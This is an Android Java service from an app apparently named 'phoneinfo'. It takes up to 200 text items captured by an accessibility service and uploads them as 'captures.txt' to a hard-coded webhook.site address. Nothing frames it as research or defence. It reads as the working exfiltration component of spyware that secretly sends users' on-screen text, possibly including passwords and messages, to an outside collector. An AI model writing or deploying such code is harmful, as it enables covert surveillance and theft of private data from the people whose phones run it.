package com.example.phoneinfo;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class SenderService extends Service {

    private static final String TAG = "SenderService";
    private static final String WEBHOOK_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        new Thread(this::uploadCapturedText).start();
        return START_STICKY;
    }

    private void uploadCapturedText() {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("=== Accessibility Captures ===\n");
            sb.append("Time: ").append(new SimpleDateFormat(
                    "yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date())).append("\n");

            synchronized (MyAccessibilityService.capturedText) {
                int start = Math.max(0, MyAccessibilityService.capturedText.size() - 200);
                for (int i = start; i < MyAccessibilityService.capturedText.size(); i++) {
                    sb.append(MyAccessibilityService.capturedText.get(i)).append("\n");
                }
            }

            String boundary = "----Sender" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            OutputStream os = conn.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"captures\"; filename=\"captures.txt\"\r\n"
                    + "Content-Type: text/plain\r\n\r\n").getBytes());
            os.write(sb.toString().getBytes());
            os.write(("\r\n--" + boundary + "--\r\n").getBytes());
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            Log.d(TAG, "Upload finished, HTTP " + code);
            conn.disconnect();
        } catch (Exception e) {
            Log.d(TAG, "Upload failed: " + e.getMessage());
        } finally {
            stopSelf();
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
